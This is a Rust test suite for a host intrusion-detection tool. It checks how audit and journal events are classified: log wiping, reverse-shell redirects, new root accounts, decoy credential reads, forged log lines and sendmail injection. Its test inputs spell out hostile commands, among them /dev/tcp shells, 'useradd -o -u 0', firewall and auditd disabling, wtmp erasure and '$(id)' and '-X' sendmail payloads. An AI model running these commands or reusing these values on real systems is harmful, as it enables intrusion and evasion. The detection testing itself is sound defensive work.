        // a timer deleting rotated logs isn't "wiping logs"; a live log or a person is
        for (n, auid, cmd, flagged) in [
            (60, "4294967295", "rm -f /var/log/sysstat/sa09", false),
            (
                61,
                "4294967295",
                "rm -f /var/log/syslog.4.gz /var/log/syslog.5.gz",
                false,
            ),
            (62, "4294967295", "rm -f /var/log/auth.log", true),
            (
                63,
                "4294967295",
                "rm -f /var/log/syslog.2.gz /var/log/wtmp",
                true,
            ),
            (64, "1000", "rm -f /var/log/sysstat/sa09", true),
        ] {
            let f = exec(
                &mut w,
                n,
                &format!("pid=84 auid={auid} uid=0 exe=\"/usr/bin/rm\""),
                &argv(cmd),
            );
            assert_eq!(
                format!("{f:?}").contains("wiping logs")
                    || format!("{f:?}").contains("erasing login records"),
                flagged,
                "{cmd}: {f:?}"
            );
        }
        // a long read-only list that names rm and /var/log isn't erasing anything (the purge
        // test's filesystem snapshot); a shell redirect that empties a login record is
        let f = exec(
            &mut w,
            65,
            "pid=85 auid=1000 uid=0 exe=\"/usr/bin/sha256sum\"",
            &argv("sha256sum /etc/alternatives/rm /etc/shadow- /var/log/wtmp /var/log/auth.log"),
        );
        assert!(f.is_empty(), "{f:?}");
        let f = exec(
            &mut w,
            66,
            "pid=86 auid=1000 uid=0 exe=\"/usr/bin/bash\"",
            &format!(
                "argc=3 a0=\"bash\" a1=\"-c\" a2={}",
                hex("cat /dev/null > /var/log/wtmp")
            ),
        );
        assert!(format!("{f:?}").contains("erasing login records"), "{f:?}");
        // a program's name as text inside another command doesn't trigger its rule; the program
        // itself does
        for (n, exe, argv, flagged) in [
            (
                56,
                "/usr/bin/bash",
                "bash -c source x.sh && grep 'systemctl stop pahara-analyzer' y",
                false,
            ),
            (
                57,
                "/usr/bin/python3.12",
                "/usr/bin/python3 /usr/sbin/ufw --force disable",
                true,
            ),
            (58, "/usr/sbin/xtables-nft-multi", "iptables -F", true),
            (59, "/usr/bin/systemctl", "harmless stop auditd", true),
        ] {
            let a: Vec<String> = argv.split(' ').map(hex).collect();
            let rec = a
                .iter()
                .enumerate()
                .map(|(i, x)| format!("a{i}={x}"))
                .collect::<Vec<_>>()
                .join(" ");
            let f = exec(
                &mut w,
                n,
                &format!("pid=83 auid=1000 uid=0 exe=\"{exe}\""),
                &format!("argc={} {rec}", a.len()),
            );
            assert_eq!(
                format!("{f:?}").contains("turning off a defence"),
                flagged,
                "{argv}: {f:?}"
            );
        }
        // new root account by command line: "attack"; a noisy pattern stays "command"
        let f = exec(
            &mut w,
            46,
            "pid=80 auid=1000 uid=0 exe=\"/usr/sbin/useradd\"",
            &format!("argc=1 a0={}", hex("useradd -o -u 0 -g 0 -M x")),
        );
        assert!(
            matches!(&f[..], [Find::Alert { cat: "attack", .. }]),
            "{f:?}"
        );
        let f = exec(
            &mut w,
            47,
            "pid=81 auid=1000 uid=1000 exe=\"/usr/bin/bash\"",
            &format!("argc=1 a0={}", hex("bash -c exec 3<>/dev/tcp/1.1.1.1/443")),
        );
        assert!(
            matches!(&f[..], [Find::Alert { cat: "command", .. }]),
            "{f:?}"
        );
        // the shell's own -i with a stream redirect still counts anywhere in the command
        for (n, cmd) in [
            (43, "sh -i 0<&3 1>&3 2>&3"),
            (44, "bash -li >& /tmp/x"),
            (45, "nohup /bin/bash -i &>/dev/null"),
        ] {
            let f = exec(
                &mut w,
                n,
                "pid=79 auid=1000 uid=1000 exe=\"/usr/bin/bash\"",
                &format!("argc=1 a0={}", hex(cmd)),
            );
            assert!(
                format!("{f:?}").contains("interactive shell redirect"),
                "{cmd}: {f:?}"
            );
        }
        // text a normal user or web app can produce never triggers a response
        let f = exec(
            &mut w,
            5,
            "pid=78 auid=1000 uid=1000 exe=\"/usr/bin/echo\"",
            "argc=2 a0=\"echo\" a1=\"stratum+tcp://x\"",
        );
        assert!(alerted(&f) && !high(&f), "{f:?}");
    }

    #[test]
    fn things_that_must_not_trigger_a_response() {
        let mut w = ExecWatch::default();
        // health check to localhost
        let f = exec(
            &mut w,
            3,
            "pid=1 auid=4294967295 uid=0 exe=\"/usr/bin/bash\"",
            &format!(
                "argc=3 a0=\"bash\" a1=\"-c\" a2={}",
                hex("exec 3<>/dev/tcp/localhost/8080")
            ),
        );
        assert!(f.is_empty(), "{f:?}");
        // admin reading shadow, deleting logs, running nmap: alert at most
        for (n, cmd) in [
            (4, "cat /etc/shadow"),
            (5, "rm /var/log/syslog.2.gz"),
            (6, "nmap 10.0.0.1"),
        ] {
            let args: Vec<String> = cmd
                .split(' ')
                .enumerate()
                .map(|(i, a)| format!("a{i}=\"{a}\""))
                .collect();
            let f = exec(
                &mut w,
                n,
                "pid=9 auid=1000 uid=0 exe=\"/usr/bin/x\"",
                &format!("argc={} {}", args.len(), args.join(" ")),
            );
            assert!(!high(&f) && alerted(&f), "{cmd}: {f:?}");
        }
        // nc without -e or -l: nothing
        let f = exec(
            &mut w,
            7,
            "pid=9 auid=1000 uid=0 exe=\"/usr/bin/nc\"",
            "argc=3 a0=\"nc\" a1=\"-z\" a2=\"host\"",
        );
        assert!(f.is_empty(), "{f:?}");
        // ordinary commands
        let f = exec(
            &mut w,
            8,
            "pid=9 auid=1000 uid=1000 exe=\"/usr/bin/ls\"",
            "argc=2 a0=\"ls\" a1=\"-la\"",
        );
        assert!(f.is_empty());
    }

    #[test]
    fn decoys_and_modules() {
        let mut w = ExecWatch::default();
        w.decoys
            .insert("decoy1".into(), "/root/.aws/credentials.bak".into());
        w.decoys
            .insert("decoy2".into(), "/home/alice/.ssh/id_ed25519.bak".into());
        w.decoy_owner.insert("decoy2".into(), 1001);
        w.decoy_ignore.push("/usr/bin/rsync".into());
        w.self_exe = Some("/usr/bin/pahara".into());
        let d = |n: u32, sys: &str| format!("pid=5 auid=1000 {sys} key=\"decoy1\" n{n}");
        // root reading a decoy in a live session: acts
        assert!(high(&exec(
            &mut w,
            10,
            &d(10, "uid=0 euid=0 tty=pts0 exe=\"/usr/bin/cat\""),
            ""
        )));
        // root searching or copying a whole dir: alert, no response
        for (n, tool) in [
            (30, "/usr/bin/grep"),
            (31, "/bin/tar"),
            (32, "/usr/bin/cp"),
            (33, "/usr/bin/rg"),
        ] {
            let f = exec(
                &mut w,
                n,
                &d(n, &format!("uid=0 euid=0 tty=pts0 exe=\"{tool}\"")),
                "",
            );
            assert!(alerted(&f) && !high(&f), "{tool}: {f:?}");
        }
        // same names from elsewhere still act
        for (n, tool) in [
            (34, "/tmp/grep"),
            (35, "/usr/local/bin/tar"),
            (36, "/usr/bin/grep2"),
        ] {
            let f = exec(
                &mut w,
                n,
                &d(n, &format!("uid=0 euid=0 tty=pts0 exe=\"{tool}\"")),
                "",
            );
            assert!(high(&f), "{tool}: {f:?}");
        }
        // no tty (cron, service, `ssh host cmd`): alert, no response
        let f = exec(
            &mut w,
            11,
            &d(11, "uid=0 euid=0 tty=(none) exe=\"/usr/bin/cat\""),
            "",
        );
        assert!(alerted(&f) && !high(&f), "{f:?}");
        // allowed backup tool on a schedule: digest note
        let f = exec(
            &mut w,
            12,
            &d(12, "uid=0 euid=0 tty=(none) exe=\"/usr/bin/rsync\""),
            "",
        );
        assert!(matches!(&f[..], [Find::Note { cat: "decoy", .. }]), "{f:?}");
        // a copy of rsync elsewhere isn't allowed
        assert!(high(&exec(
            &mut w,
            13,
            &d(13, "uid=0 euid=0 tty=pts1 exe=\"/tmp/rsync\""),
            ""
        )));
        // refused by permissions (normal user): alert
        let f = exec(
            &mut w,
            14,
            &format!(
                "success=no {}",
                d(14, "uid=1000 tty=pts0 exe=\"/usr/bin/grep\"")
            ),
            "",
        );
        assert!(alerted(&f) && !high(&f));
        // pahara itself isn't special
        assert!(high(&exec(
            &mut w,
            15,
            &d(15, "uid=0 euid=0 tty=pts0 exe=\"/usr/bin/pahara\""),
            ""
        )));
        // another account reading a loosened home decoy: alert only
        let f = exec(
            &mut w,
            17,
            "pid=5 auid=1002 uid=1002 euid=1002 tty=pts0 exe=\"/usr/bin/cat\" key=\"decoy2\"",
            "",
        );
        assert!(alerted(&f) && !high(&f), "{f:?}");
        // home decoy read by its owner: alert only
        let f = exec(
            &mut w,
            16,
            "pid=5 auid=1001 uid=1001 tty=pts0 exe=\"/usr/bin/cat\" key=\"decoy2\"",
            "",
        );
        assert!(alerted(&f) && !high(&f), "{f:?}");
        // kernel modules: person -> alert, service -> note
        assert!(alerted(&exec(
            &mut w,
            17,
            "pid=5 auid=1000 uid=0 exe=\"/usr/bin/kmod\" key=\"kmod\"",
            ""
        )));
        let f = exec(
            &mut w,
            18,
            "pid=5 auid=4294967295 uid=0 exe=\"/usr/bin/kmod\" key=\"kmod\"",
            "",
        );
        assert!(
            matches!(&f[..], [Find::Note { cat: "kernel", .. }]),
            "{f:?}"
        );
    }

    #[test]
    fn sshd_addresses_come_only_from_the_end_of_the_line() {
        // client-chosen banner or user name can't pick the address
        assert!(journal("sshd", "kex_exchange_identification: client sent invalid protocol identifier \"Failed 1.1.1.1\"").is_empty());
        assert!(
            journal(
                "sshd",
                "Received disconnect from 45.1.2.3 port 1:11: Failed 8.8.8.8 [preauth]"
            )
            .is_empty()
        );
        assert_eq!(
            journal(
                "sshd",
                "Invalid user x from 1.1.1.1 port 22 from 45.1.2.3 port 5000"
            ),
            vec![Find::SshFail {
                ip: "45.1.2.3".into()
            }]
        );
        assert_eq!(
            journal(
                "sshd",
                "Failed password for invalid user root from 1.1.1.1 port 22 ssh2 from 45.1.2.4 port 5001 ssh2"
            ),
            vec![Find::SshFail {
                ip: "45.1.2.4".into()
            }]
        );
        assert_eq!(
            journal(
                "sshd",
                "Connection closed by authenticating user root 45.1.2.5 port 5002 [preauth]"
            ),
            vec![Find::SshFail {
                ip: "45.1.2.5".into()
            }]
        );
        // IPv4-mapped IPv6 is normalised
        assert_eq!(
            journal("sshd", "Invalid user a from ::ffff:45.1.2.6 port 1"),
            vec![Find::SshFail {
                ip: "45.1.2.6".into()
            }]
        );
    }

    #[test]
    fn auditd_suspending_is_an_alert() {
        let e = |uid: u32, msg: &str| Entry {
            id: "auditd".into(),
            msg: msg.into(),
            uid: Some(uid),
            comm: String::new(),
        };
        for m in [
            "Audit daemon is suspending logging due to no space left on logging partition.",
            "Audit daemon has no space left on logging partition",
            "Audit daemon is low on disk space for logging",
        ] {
            let f = journal_checked(&e(0, m));
            assert!(
                matches!(&f[..], [Find::Alert { cat: "system", text }] if text.contains("STOPPED RECORDING")),
                "{f:?}"
            );
        }
        assert!(matches!(
            &journal_checked(&e(0, "Audit daemon is attempting to resume logging."))[..],
            [Find::Note { .. }]
        ));
        assert!(journal_checked(&e(0, "Audit daemon rotating log files")).is_empty());
        // only root's auditd can say so
        assert!(matches!(
            &journal_checked(&e(1000, "Audit daemon is suspending logging"))[..],
            [Find::Alert { cat: "forgery", .. }]
        ));
    }

    #[test]
    fn the_decoy_login_name() {
        let e = |id: &str, uid: u32, msg: &str| Entry {
            id: id.into(),
            msg: msg.into(),
            uid: Some(uid),
            comm: String::new(),
        };
        let n = "deployk3x9";
        for (m, ip) in [
            (
                "Invalid user deployk3x9 from 45.1.2.3 port 5000",
                "45.1.2.3",
            ),
            (
                "Failed password for invalid user deployk3x9 from ::ffff:45.1.2.4 port 22 ssh2",
                "45.1.2.4",
            ),
            (
                "Connection closed by invalid user deployk3x9 45.1.2.5 port 1 [preauth]",
                "45.1.2.5",
            ),
            (
                "Disconnected from invalid user deployk3x9 45.1.2.6 port 1 [preauth]",
                "45.1.2.6",
            ),
        ] {
            assert_eq!(decoy_login(&e("sshd", 0, m), n).as_deref(), Some(ip), "{m}");
        }
        assert_eq!(
            decoy_login(
                &e(
                    "sshd-session",
                    0,
                    "Invalid user deployk3x9 from 45.1.2.3 port 5"
                ),
                n
            )
            .as_deref(),
            Some("45.1.2.3")
        );
        for (id, uid, m) in [
            // the address is sshd's last one: a name can't name someone else's to get it banned
            (
                "sshd",
                0,
                "Invalid user deployk3x9 from 10.0.0.1 port 22 from 45.1.2.7 port 9",
            ),
            ("sshd", 0, "Invalid user admin from 45.1.2.3 port 5000"),
            (
                "sshd",
                0,
                "Invalid user xdeployk3x9 from 45.1.2.3 port 5000",
            ),
            // forged: sshd logs as root
            (
                "sshd",
                1000,
                "Invalid user deployk3x9 from 45.1.2.3 port 5000",
            ),
            (
                "myapp",
                0,
                "Invalid user deployk3x9 from 45.1.2.3 port 5000",
            ),
        ] {
            assert_eq!(decoy_login(&e(id, uid, m), n), None, "{id} {uid} {m}");
        }
        assert_eq!(
            decoy_login(&e("sshd", 0, "Invalid user  from 45.1.2.3 port 5"), ""),
            None
        );
    }

    #[test]
    fn a_service_account_starting_a_shell() {
        let mut w = ExecWatch {
            service_users: vec!["www-data".into(), "postgres".into()],
            ..Default::default()
        };
        w.users.insert(33, "www-data".into());
        w.users.insert(1000, "hash".into());
        let rec = |uid: u32, auid: &str, exe: &str| {
            format!("pid=9 ppid=8 auid={auid} uid={uid} euid={uid} tty=(none) exe=\"{exe}\"")
        };
        let service_shell = |f: &[Find]| matches!(f, [Find::Alert { cat: "attack", text }] if text.contains(SERVICE_SHELL));
        // PHP system("id") under php-fpm
        let f = exec(
            &mut w,
            1,
            &rec(33, "4294967295", "/usr/bin/dash"),
            &argv("sh -c id"),
        );
        assert!(service_shell(&f), "{f:?}");
        let f = exec(
            &mut w,
            2,
            &rec(33, "4294967295", "/bin/busybox"),
            &argv("sh -c id"),
        );
        assert!(service_shell(&f), "{f:?}");
        // an admin's sudo -u www-data, or www-data's cron job: a login session
        assert!(!alerted(&exec(
            &mut w,
            3,
            &rec(33, "1000", "/usr/bin/dash"),
            &argv("sh -c id")
        )));
        // not a shell, or not a service account
        assert!(!alerted(&exec(
            &mut w,
            4,
            &rec(33, "4294967295", "/usr/bin/convert"),
            &argv("convert a.png b.jpg")
        )));
        assert!(!alerted(&exec(
            &mut w,
            5,
            &rec(1000, "4294967295", "/usr/bin/dash"),
            &argv("sh -c id")
        )));
        // inside a container (entrypoint scripts): rate-limited
        let f = exec(
            &mut w,
            6,
            &format!(
                "{} pahara_ctr=3f2a9c1be0d8",
                rec(33, "4294967295", "/usr/bin/dash")
            ),
            &argv("sh -c id"),
        );
        assert!(
            matches!(&f[..], [Find::Alert { cat: "command", .. }]),
            "{f:?}"
        );
        // PHP mail(): exactly sendmail, maybe one sender; anything more still alerts
        let mut mail = |n: u32, cmd: &str| {
            let e = format!("argc=3 a0={} a1={} a2={}", hex("sh"), hex("-c"), hex(cmd));
            exec(&mut w, n, &rec(33, "4294967295", "/usr/bin/dash"), &e)
        };
        for (n, ok) in [
            "/usr/sbin/sendmail -t -i",
            "/usr/sbin/sendmail -t -i -fwordpress@example.com",
            "/usr/sbin/sendmail -t -i -f'shop@example.com'",
        ]
        .iter()
        .enumerate()
        {
            assert!(!alerted(&mail(10 + n as u32, ok)), "{ok}");
        }
        for (n, bad) in [
            "/usr/sbin/sendmail -t -i -X/var/www/html/x.php -fa@b.c",
            "/usr/sbin/sendmail -t -i -fa@b.c -X/tmp/x",
            "/usr/sbin/sendmail -t -i; id",
            "/usr/sbin/sendmail -t -i -fa@b.c$(id)",
            "/tmp/sendmail -t -i",
            "/usr/sbin/sendmail -t -i\nid",
        ]
        .iter()
        .enumerate()
        {
            assert!(service_shell(&mail(20 + n as u32, bad)), "{bad}");
        }
    }

    #[test]
    fn forged_log_lines_are_reported_not_believed() {
        let e = |id: &str, uid: Option<u32>, comm: &str, msg: &str| Entry {
            id: id.into(),
            msg: msg.into(),
            uid,
            comm: comm.into(),
        };
        let real = journal_checked(&e(
            "sshd",
            Some(0),
            "sshd",
            "Accepted publickey for hash from 45.1.2.8 port 1 ssh2: ED25519 SHA256:abc",
        ));
        assert!(matches!(&real[..], [Find::Login { .. }]), "{real:?}");
        for forged in [
            e(
                "sshd",
                Some(1000),
                "logger",
                "Accepted password for root from 203.0.113.9 port 22 ssh2",
            ),
            e(
                "sshd",
                None,
                "",
                "Failed password for root from 1.1.1.1 port 22 ssh2",
            ),
            e("useradd", Some(33), "php", "new user: name=evil"),
            e(
                "sudo",
                Some(1000),
                "python3",
                "bob : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/true",
            ),
        ] {
            let f = journal_checked(&forged);
            assert!(
                matches!(&f[..], [Find::Alert { text, .. }] if text.starts_with("FORGED LOG LINE")),
                "{f:?}"
            );
        }
        // setuid tools log with the caller's uid; an exited sender has no _COMM
        let sudo = "hash : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/true";
        let f = journal_checked(&e("sudo", Some(1000), "sudo", sudo));
        assert!(
            matches!(&f[..], [Find::Note { text, .. }] if !text.contains("confirmed")),
            "{f:?}"
        );
        let f = journal_checked(&e("sudo", Some(1000), "", sudo));
        assert!(
            matches!(&f[..], [Find::Note { text, .. }] if text.ends_with("(sender could not be confirmed)")),
            "{f:?}"
        );
        // sshd's session process logs as the user: not forged
        let f = journal_checked(&e(
            "sshd",
            Some(1000),
            "sshd",
            "Disconnected from user hash 2001:db8::1 port 5",
        ));
        assert!(
            matches!(&f[..], [Find::Note { text, .. }] if text == "logout: hash from 2001:db8::1"),
            "{f:?}"
        );
        assert!(
            journal_checked(&e(
                "sshd",
                Some(1000),
                "sshd",
                "Received disconnect from 1.2.3.4 port 5:11: bye"
            ))
            .is_empty()
        );
        let line = r#"{"SYSLOG_IDENTIFIER":"sshd","MESSAGE":"x","_UID":"0","_COMM":"sshd"}"#;
        assert_eq!(
            journal_entry(line).map(|e| (e.uid, e.comm)),
            Some((Some(0), "sshd".into()))
        );
    }

    #[test]
    fn failed_sudo_alerts_even_with_a_command() {
        for m in [
            "bob : 3 incorrect password attempts ; TTY=pts/0 ; PWD=/home/bob ; USER=root ; COMMAND=/bin/bash",
            "eve : user NOT in sudoers ; TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/id",
            "eve : command not allowed ; TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/bin/sh",
        ] {
            assert!(
                matches!(&journal("sudo", m)[..], [Find::Alert { cat: "sudo", .. }]),
                "{m}"
            );
        }
        // one typo then success: no alert
        assert!(
            journal(
                "sudo",
                "pam_unix(sudo:auth): authentication failure; logname=bob uid=1000"
            )
            .is_empty()
        );
    }

    #[test]
    fn decoded_names_cannot_carry_control_characters() {
        // "/tmp/x\nCRITICAL" hex-encoded by auditd
        assert_eq!(
            decode("2F746D702F780A435249544943414C"),
            "/tmp/x\\nCRITICAL"
        );
        assert_eq!(decode("\"plain\""), "plain");
    }

    #[test]
    fn audit_lines_with_a_node_prefix_and_hex_names() {
        let mut w = ExecWatch::default();
        w.decoys
            .insert("pahara-decoy1".into(), "/root/.aws/credentials.bak".into());
        // exe "/tmp/a b" (hex-encoded) with a node= prefix
        let f = w.feed(r#"node=web1 type=SYSCALL msg=audit(1700000000.1:5): arch=c000003e syscall=257 success=yes exit=3 pid=9 auid=1001 uid=0 euid=0 tty=pts0 comm=612062 exe=2F746D702F612062 key="pahara-decoy1""#);
        let mut all = f;
        all.extend(w.feed("node=web1 type=EOE msg=audit(1700000000.1:5):"));
        assert!(
            all.iter()
                .any(|f| matches!(f, Find::High { exe, .. } if exe == "/tmp/a b")),
            "{all:?}"
        );
    }

    #[test]
    fn certificate_and_hostbased_logins_are_reported_with_sshds_address() {
        let f = journal(
            "sshd",
            "Accepted publickey for hash from 203.0.113.4 port 5000 ssh2: ED25519-CERT SHA256:certfp ID laptop (serial 7) CA ED25519 SHA256:cafp",
        );
        assert!(
            matches!(&f[..], [Find::Login { ip, fingerprint, .. }] if ip == "203.0.113.4" && fingerprint == "SHA256:certfp"),
            "{f:?}"
        );
        // hostbased: client-chosen names after "ssh2:", sshd's address comes first
        let f = journal(
            "sshd",
            "Accepted hostbased for hash from 203.0.113.4 port 5000 ssh2: client user \"x from 6.6.6.6 port 1 ssh2\", client host \"h\"",
        );
        assert!(
            matches!(&f[..], [Find::Login { ip, method, .. }] if ip == "203.0.113.4" && method == "hostbased"),
            "{f:?}"
        );
    }

    #[test]
    fn two_step_logins_carry_the_key() {
        assert_eq!(
            journal(
                "sshd",
                "Partial publickey for hash from 203.0.113.4 port 5000 ssh2: ED25519 SHA256:abc"
            ),
            vec![Find::Partial {
                ip: "203.0.113.4".into(),
                port: 5000,
                fingerprint: "SHA256:abc".into()
            }]
        );
        assert!(matches!(
            &journal("sshd", "Accepted keyboard-interactive/pam for hash from 203.0.113.4 port 5000 ssh2")[..],
            [Find::Login { port: 5000, fingerprint, .. }] if fingerprint.is_empty()
        ));
        assert!(matches!(
            &journal(
                "systemd-journald",
                "Suppressed 1201 messages from ssh.service"
            )[..],
            [Find::Alert { cat: "system", .. }]
        ));
    }

    #[test]
    fn journal_lines() {
        let f = journal(
            "sshd",
            "Accepted publickey for hash from 45.1.2.8 port 5000 ssh2: ED25519 SHA256:abc",
        );
        assert_eq!(
            f,
            vec![Find::Login {
                user: "hash".into(),
                ip: "45.1.2.8".into(),
                port: 5000,
                method: "publickey".into(),
                fingerprint: "SHA256:abc".into()
            }]
        );
        assert_eq!(
            journal("sshd", "Invalid user admin from 45.1.2.3 port 1"),
            vec![Find::SshFail {
                ip: "45.1.2.3".into()
            }]
        );
        assert!(matches!(
            &journal(
                "sudo",
                "hash : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/apt update"
            )[0],
            Find::Note { cat: "sudo", .. }
        ));
        assert!(matches!(
            &journal("sudo", "hash : 3 incorrect password attempts ; TTY=pts/0")[0],
            Find::Alert { .. }
        ));
        assert!(matches!(
            &journal("useradd", "new user: name=evil, UID=0")[0],
            Find::Alert { cat: "account", .. }
        ));
        assert!(journal("cron", "anything").is_empty());
        let j = r#"{"SYSLOG_IDENTIFIER":"sshd","MESSAGE":[65,99,99]}"#;
        assert_eq!(journal_fields(j), Some(("sshd".into(), "Acc".into())));
    }

    #[test]
    fn web_probes() {
        assert_eq!(
            web_probe(
                r#"203.0.113.9 - - [14/Dec/2026:10:00:00 +0000] "GET /.env HTTP/1.1" 404 0 "-" "curl""#
            ),
            Some("203.0.113.9".into())
        );
        assert_eq!(
            web_probe(
                r#"{"request":{"client_ip":"198.51.100.4","uri":"/.git/config"},"status":404}"#
            ),
            Some("198.51.100.4".into())
        );
        // existing page or WordPress path: never
        assert_eq!(
            web_probe(r#"203.0.113.9 - - [x] "GET /index.html HTTP/1.1" 200 0 "-" "-""#),
            None
        );
        assert_eq!(
            web_probe(r#"203.0.113.9 - - [x] "GET /wp-login.php HTTP/1.1" 404 0 "-" "-""#),
            None
        );
        // probe text in Referer or User-Agent doesn't count
        assert_eq!(
            web_probe(r#"203.0.113.9 - - [x] "GET / HTTP/1.1" 404 0 "http://x/.env" "/.git/""#),
            None
        );
        // a probe that got a 200 doesn't count
        assert_eq!(
            web_probe(r#"203.0.113.9 - - [x] "GET /.env HTTP/1.1" 200 0 "-" "-""#),
            None
        );
    }

    #[test]
    fn kernel_packages_docker() {
        let mut usb = String::new();
        // outbound block: never counted
        assert!(kernel("[UFW BLOCK] IN= OUT=eth0 SRC=5.6.7.8 DST=1.2.3.4 PROTO=TCP SPT=40000 DPT=25 SYN URGP=0", &mut usb, true).is_empty());
        // a reply packet (ACK) isn't a scan
        assert!(kernel("[UFW BLOCK] IN=eth0 OUT= SRC=1.2.3.4 DST=5.6.7.8 PROTO=TCP SPT=443 DPT=40000 ACK SYN URGP=0", &mut usb, true).is_empty());
        assert_eq!(
            kernel(
                "[UFW BLOCK] IN=eth0 OUT= MAC=00:11 SRC=1.2.3.4 DST=5.6.7.8 LEN=60 TTL=50 PROTO=TCP SPT=1 DPT=23 WINDOW=64240 RES=0x00 SYN URGP=0",
                &mut usb,
                true
            ),
            vec![Find::Blocked {
                ip: "1.2.3.4".into(),
                port: 23
            }]
        );
        kernel(
            "usb 1-1: New USB device found, idVendor=0781, idProduct=5567",
            &mut usb,
            true,
        );
        assert!(matches!(
            &kernel(
                "usb-storage 1-1:1.0: USB Mass Storage device detected",
                &mut usb,
                true
            )[0],
            Find::Alert { cat: "usb", .. }
        ));
        assert!(matches!(
            &package("2026-12-14 06:00:01 upgrade curl:amd64 8.5.0-2 8.5.0-3")[0],
            Find::Note { cat: "package", .. }
        ));
        let d = r#"{"Type":"container","Action":"start","Actor":{"Attributes":{"name":"web","image":"nginx"}}}"#;
        assert_eq!(
            docker(d),
            vec![Find::Note {
                cat: "container",
                text: "start: web (nginx)".into()
            }]
        );
    }
}
